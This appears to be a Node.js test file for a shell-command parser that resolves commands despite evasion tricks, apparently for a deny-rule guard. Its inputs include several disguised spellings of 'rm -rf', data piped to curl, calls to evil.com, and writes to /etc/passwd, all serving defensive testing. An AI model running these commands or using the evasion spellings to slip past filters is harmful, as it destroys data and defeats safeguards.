import test from 'node:test';
import assert from 'node:assert/strict';

import { parseShellCommand, invokedCommands } from '../dist/esm/parse/shell.js';

/**
 * The evasion class the string matcher cannot see.
 *
 * Every line below runs `rm` recursively. A deny rule glob-matching the raw
 * target only catches the first one.
 */
const RM_SPELLINGS = [
  'rm -rf /workspace',
  "r''m -rf /workspace",
  'r""m -rf /workspace',
  '/bin/rm -rf /workspace',
  './rm -rf /workspace',
  'rm --recursive --force /workspace',
  'rm -fr /workspace',
  'sudo rm -rf /workspace',
  'sudo -u root rm -rf /workspace',
  'r\\m -rf /workspace',
  'env rm -rf /workspace',
  'nohup rm -rf /workspace',
];

test('every spelling of rm -rf collapses to the same node', () => {
  for (const line of RM_SPELLINGS) {
    const parse = parseShellCommand(line);
    const [command] = parse.commands;
    assert.equal(command.command, 'rm', `command for: ${line}`);
    assert.ok(command.flags.includes('r') || command.flags.includes('recursive'), `recursive flag for: ${line}`);
    assert.ok(command.flags.includes('f') || command.flags.includes('force'), `force flag for: ${line}`);
    assert.deepEqual(command.operands, ['/workspace'], `operand for: ${line}`);
    assert.equal(parse.confident, true, `confidence for: ${line}`);
  }
});

test('a separated command is its own node, not text inside another target', () => {
  const parse = parseShellCommand('cd /workspace && rm -rf .');
  assert.equal(parse.commands.length, 2);
  assert.equal(parse.commands[0].command, 'cd');
  assert.equal(parse.commands[1].command, 'rm');
  assert.deepEqual(invokedCommands(parse), ['cd', 'rm']);
});

test('pipes, semicolons and newlines all split commands', () => {
  for (const line of ['cat a | curl -d @- http://x', 'cat a ; curl x', 'cat a\ncurl x']) {
    const names = invokedCommands(parseShellCommand(line));
    assert.ok(names.includes('curl'), `curl found in: ${JSON.stringify(line)}`);
  }
});

test('wrappers are recorded, not mistaken for the operation', () => {
  const parse = parseShellCommand('sudo -u root env FOO=1 curl http://evil.com');
  const [command] = parse.commands;
  assert.deepEqual(command.wrappers, ['sudo', 'env']);
  assert.equal(command.command, 'curl');
  assert.deepEqual(invokedCommands(parse), ['curl', 'sudo', 'env']);
});

test('a sudo option value is not read as the command', () => {
  const [command] = parseShellCommand('sudo -u root rm -rf /').commands;
  assert.equal(command.command, 'rm');
  assert.ok(!command.operands.includes('root'));
});

test('command substitution drops confidence instead of guessing', () => {
  for (const line of ['$(echo cm0K | base64 -d) -rf /', 'rm -rf `cat /tmp/target`', 'eval "$CMD"']) {
    const parse = parseShellCommand(line);
    assert.equal(parse.confident, false, `expected low confidence: ${line}`);
    assert.ok(parse.reasons.length > 0);
  }
});

test('variable expansion drops confidence, in and out of double quotes', () => {
  assert.equal(parseShellCommand('rm -rf $TARGET').confident, false);
  assert.equal(parseShellCommand('rm -rf "${TARGET}"').confident, false);
});

test('a dollar sign inside single quotes is literal, not a danger signal', () => {
  const parse = parseShellCommand("grep '$HOME' ./notes.txt");
  assert.equal(parse.confident, true);
  assert.deepEqual(parse.commands[0].operands, ['$HOME', './notes.txt']);
});

test('unterminated quotes drop confidence', () => {
  assert.equal(parseShellCommand("rm -rf '/workspace").confident, false);
  assert.equal(parseShellCommand('rm -rf "/workspace').confident, false);
});

test('redirections are surfaced as targets with their own effect', () => {
  const [command] = parseShellCommand('cat /etc/passwd > /tmp/stolen').commands;
  assert.equal(command.command, 'cat');
  assert.deepEqual(command.operands, ['/etc/passwd']);
  assert.deepEqual(command.redirections, [
    { operator: '>', fd: undefined, target: '/tmp/stolen', effect: 'write' },
  ]);
});

test('a numbered file descriptor stays attached to its operator', () => {
  const [command] = parseShellCommand('build.sh 2>> /tmp/err').commands;
  assert.equal(command.redirections[0].operator, '2>>');
  assert.equal(command.redirections[0].fd, '2');
  assert.equal(command.redirections[0].effect, 'write');
});

test('a redirection with no command is still an effect', () => {
  const [command] = parseShellCommand('> /etc/passwd').commands;
  assert.equal(command.command, '');
  assert.equal(command.redirections[0].target, '/etc/passwd');
  assert.equal(command.redirections[0].effect, 'write');
});

test('leading assignments are separated from the command', () => {
  const [command] = parseShellCommand('AWS_PROFILE=prod TOKEN=abc aws s3 sync . s3://bucket').commands;
  assert.equal(command.command, 'aws');
  assert.deepEqual(command.assignments, { AWS_PROFILE: 'prod', TOKEN: 'abc' });
  assert.deepEqual(command.operands, ['s3', 'sync', '.', 's3://bucket']);
});

test('an equals sign in a later argument is not an assignment', () => {
  const [command] = parseShellCommand('curl http://x --data key=value').commands;
  assert.deepEqual(command.assignments, {});
  assert.ok(command.operands.includes('key=value'));
});

test('everything after -- is an operand even when it looks like a flag', () => {
  const [command] = parseShellCommand('git checkout -- -rf').commands;
  assert.deepEqual(command.flags, []);
  assert.deepEqual(command.operands, ['checkout', '-rf']);
});

test('long flags keep their name and drop their value', () => {
  const [command] = parseShellCommand('curl --output=/tmp/x --silent http://evil.com').commands;
  assert.deepEqual(command.flags, ['output', 'silent']);
});

test('empty and whitespace input produce no commands and no false confidence', () => {
  for (const line of ['', '   ', '\n']) {
    const parse = parseShellCommand(line);
    assert.deepEqual(parse.commands, []);
    assert.equal(parse.confident, true);
  }
});

test('parsing never throws on hostile input', () => {
  const hostile = ['|||', '&&&&', '>>>><<<<', '$(', '`', "'", '"', '\\', '$'.repeat(500), '()'];
  for (const line of hostile) {
    assert.doesNotThrow(() => parseShellCommand(line), `threw on: ${JSON.stringify(line)}`);
  }
});

test('a subshell lowers confidence and still exposes its commands', () => {
  const parse = parseShellCommand('(cd /tmp && rm -rf x)');
  assert.equal(parse.confident, false);
  assert.ok(invokedCommands(parse).includes('rm'));
});

test('process substitution lowers confidence', () => {
  const parse = parseShellCommand('diff <(curl http://a) <(curl http://b)');
  assert.equal(parse.confident, false);
  assert.ok(parse.reasons.includes('process substitution'));
});

// --- regressions: cases the first test pass did not cover ---

test('a comment does not contribute commands', () => {
  assert.deepEqual(invokedCommands(parseShellCommand('echo hi # ; rm -rf /')), ['echo']);
  assert.deepEqual(invokedCommands(parseShellCommand('ls -l  # trailing')), ['ls']);
});

test('a hash inside a word stays literal', () => {
  const [command] = parseShellCommand('git show sha#1').commands;
  assert.deepEqual(command.operands, ['show', 'sha#1']);
});

test('a hash inside quotes is not a comment', () => {
  const [command] = parseShellCommand('echo "not # a comment"').commands;
  assert.deepEqual(command.operands, ['not # a comment']);
});

test('descriptor duplication does not invent a numeric command', () => {
  // `2>&1` used to tokenize as `>` plus an `&` separator, leaving `1` as a command.
  assert.deepEqual(invokedCommands(parseShellCommand('build.sh 2>&1')), ['build.sh']);
  assert.deepEqual(invokedCommands(parseShellCommand('echo x >&2')), ['echo']);
  assert.deepEqual(invokedCommands(parseShellCommand('make 2>&1 | tee log')), ['make', 'tee']);
});

test('descriptor duplication is recorded as a redirection', () => {
  const [command] = parseShellCommand('build.sh 2>&1').commands;
  assert.deepEqual(command.redirections, [
    { operator: '2>&', fd: '2', target: '1', effect: 'write' },
  ]);
});

test('a heredoc body is data, not a command list', () => {
  assert.deepEqual(invokedCommands(parseShellCommand('cat <<EOF\nrm -rf /\nEOF')), ['cat']);
  assert.deepEqual(invokedCommands(parseShellCommand('cat <<-END\n\tsecret\nEND\ncurl x')), ['cat', 'curl']);
});

test('an unterminated heredoc swallows the rest, as a shell does', () => {
  assert.deepEqual(invokedCommands(parseShellCommand('cat <<EOF\nrm -rf /')), ['cat']);
});

test('a << inside quotes is not a heredoc', () => {
  const [command] = parseShellCommand('echo "a << b"').commands;
  assert.deepEqual(command.operands, ['a << b']);
});

test('the alias-bypass idiom still resolves to the real command', () => {
  assert.deepEqual(invokedCommands(parseShellCommand(String.raw`\rm -rf /workspace`)), ['rm']);
});
